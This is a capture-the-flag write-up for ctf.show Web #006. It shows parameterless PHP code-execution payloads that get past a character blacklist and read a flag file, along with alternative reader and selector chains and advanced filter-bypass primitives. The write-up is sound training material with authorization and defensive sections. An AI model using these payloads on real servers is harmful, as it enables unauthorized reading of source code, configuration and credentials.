# ctf.show Web #006 — One-Line Shell Mutation: Parameterless RCE

> **TL;DR**: The page executes arbitrary PHP, but only allows letters, numbers, underscores,
> parentheses and semicolons. No quotes means you cannot write `"flag.php"`. Instead, chain
> zero-argument built-ins to compute the filename at runtime:
> `show_source(next(array_reverse(scandir(getcwd()))));`

| Item | Detail |
|---|---|
| Platform | ctf.show — Web Application Security & Protection, Chapter 2 |
| Challenge | One-Line Webshell Mutation |
| Vulnerability | Parameterless Remote Code Execution with a character blacklist (CWE-94) |
| Flag | `CTF{shell_code_base64_bypass}` |
| Difficulty | Beginner / Intermediate |

---

## 1. What This Challenge Tests

The page is a PHP code executor: type PHP into the textarea, click **Execute Code**, and the
server runs it. The obvious attempt is:

```php
show_source("flag.php");
```

But the executor rejects it:

```text
Error: Invalid characters detected. Only letters, numbers, underscores, parentheses and semicolons are allowed.
```

No quotes, no dots, no slashes, no commas → **you cannot write any string literal or path**.
This is the classic **parameterless RCE** puzzle: get the target filename without ever typing it,
using only function names and parentheses.

![Figure 1](images/006-01.png)
![Figure 2](images/006-02.png)
![Figure 3](images/006-03.png)

---

## 2. Recon: Enumerate the Working Directory First

Before guessing any payload, ask PHP what files exist. `getcwd()` needs no argument and
`scandir()` returns the directory listing as an array:

```php
print_r(scandir(getcwd()));
```

Output:

```text
Array
(
    [0] => .
    [1] => ..
    [2] => flag.php
    [3] => index.php
)
```

So `flag.php` is in the current directory at index `[2]`.

![Figure 4](images/006-04.png)
![Figure 5](images/006-05.png)

---

## 3. Building the Filename Without Quotes

We need a zero-argument expression that evaluates to `"flag.php"`. Reverse the array and take
the second element:

```text
Original:  [0] .   [1] ..  [2] flag.php  [3] index.php
Reversed:  [0] index.php  [1] flag.php  [2] ..  [3] .
next() advances the internal pointer once -> flag.php
```

Each function contributes one allowed character class:

| Function | Role |
|---|---|
| `getcwd()` | Returns current working directory (no path literal needed) |
| `scandir(...)` | Lists files into an array |
| `array_reverse(...)` | Puts `flag.php` at index 1 |
| `next(...)` | Returns the array element at the next pointer position (`flag.php`) |
| `show_source(...)` | Prints the source of that file (highlighted) |

---

## 4. Final Payload

Replace the default `echo 'Hello World!';` with:

```php
show_source(next(array_reverse(scandir(getcwd()))));
```

Only letters, underscores and parentheses — passes the filter. The output is the highlighted
source of `flag.php`, which contains `CTF{shell_code_base64_bypass}`. Submit it on the challenge
card and the page confirms **Correct**.

![Figure 6](images/006-06.png)
![Figure 7](images/006-07.png)

---

## 5. Alternative Payloads (Composable Modules)

"Getting the filename" and "reading the file" are independent modules, so you can mix and match.

### 5.1 Different file readers

```php
readfile(next(array_reverse(scandir(getcwd()))));
highlight_file(next(array_reverse(scandir(getcwd()))));
print_r(file(next(array_reverse(scandir(getcwd())))));
```

`show_source` is an alias of `highlight_file` (syntax-highlighted HTML output); `readfile`
outputs raw bytes more cleanly; `file` reads lines into an array.

### 5.2 Different filename selectors

| Method | Payload core | Note |
|---|---|---|
| Reverse + next | `show_source(next(array_reverse(scandir(getcwd()))))` | Standard solution, stable here |
| Slice + current | `show_source(current(array_slice(scandir(getcwd()),2,1)))` | Needs a comma — **rejected by this filter**; works on looser variants |
| Random pick | `show_source(array_rand(array_flip(scandir(getcwd()))))` | Random; may hit `.` or `..` and fail |
| Include | `include(next(array_reverse(scandir(getcwd()))))` | Executes the file rather than printing source |
| Variables | `print_r(get_defined_vars())` | Great trick on other challenges, but here only reveals a decoy `not_flag` |

### 5.3 Beyond this difficulty

On harder parameterless RCE challenges (e.g. ctf.show web42+), `scandir` or nested parentheses
may also be blocked. Common advanced primitives include `getallheaders()`,
`apache_request_headers()`, `get_defined_vars()`, `session_id()`, plus `hex2bin()` /
`base64_decode()` fed through request headers or POST parameters. The underlying idea never
changes: **smuggle data through the environment instead of literals.**

---

## 6. Pitfalls and Troubleshooting

| Attempt | Result | Reason |
|---|---|---|
| `show_source("flag.php")` | Invalid characters | Quotes are filtered |
| `array_slice(scandir(getcwd()),2,1)` | Invalid characters | Comma is filtered |
| `array_rand(array_flip(...))` | `failed to open stream` | Random pick can land on `.` or `..` |
| `include(...)` | Blank page | `flag.php` only assigns a variable and does not echo it |
| `print_r(get_defined_vars())` | `FLAG => not_flag` | Decoy value; the real flag lives in the file |

---

## 7. General Methodology (More Important Than Any Single Payload)

1. **Recon first**: `print_r(scandir(getcwd()));` — learn what files exist and where the target sits.
2. **Compute the filename** without literals: `scandir` + `array_reverse` / `next` / `current` / `array_flip`.
3. **Read or execute it**: `show_source` / `highlight_file` / `readfile` / `file` / `include`.

Because step 2 and step 3 are freely combinable, the number of working payloads is
`filename_selectors × readers`. Memorize a handful of functions from each category and you can
adapt to almost any character-restricted PHP execution puzzle.

---

## 8. Prerequisites, Permissions and Risk Notes

- **Scope**: Only run these payloads against the `ctf.show` training instance or a system you own /
  are authorized to test. Executing arbitrary PHP on someone else's server is unauthorized access.
- **Dependencies**: A browser and the lab instance. No local tooling required.
- **Data touched**: The payload only asks the remote lab to list and read files inside its own
  working directory; your local machine sends HTTP form submissions and stores nothing new.
- **Misuse consequences**: On a real host, equivalent payloads can read configuration, credentials
  and source code, or lead to full server compromise — with legal consequences.
- **Isolation and rollback**: Use the platform's disposable container, click "destroy / reset"
  when done, and never reuse lab payloads against production domains.
- **Verification**: Confirm the target is the authorized `challenge.ctf.show` instance before
  submitting code. No absolute safety guarantee — stay within the authorized scope.

---

## 9. Security Lesson

- **Never expose an arbitrary code execution feature** to untrusted users. `eval()` / `assert()` /
  dynamic execution on user input is a direct server compromise primitive.
- **Blacklists fail**: filtering quotes, dots and commas blocked the naive string literal but not
  function composition. Stronger input validation must be semantic or use an allowlist of
  explicitly safe expressions — and even then, avoid evaluating user code at all.
- **Defense in depth**: run PHP with `open_basedir`, least-privilege OS user, disabled dangerous
  functions, and keep flag files outside the web root.

---

## References

- [PHP Manual: scandir](https://www.php.net/manual/en/function.scandir.php)
- [PHP Manual: array_reverse](https://www.php.net/manual/en/function.array-reverse.php)
- [PHP Manual: highlight_file / show_source](https://www.php.net/manual/en/function.highlight-file.php)
- [OWASP: Code Injection](https://owasp.org/www-community/attacks/Code_Injection)
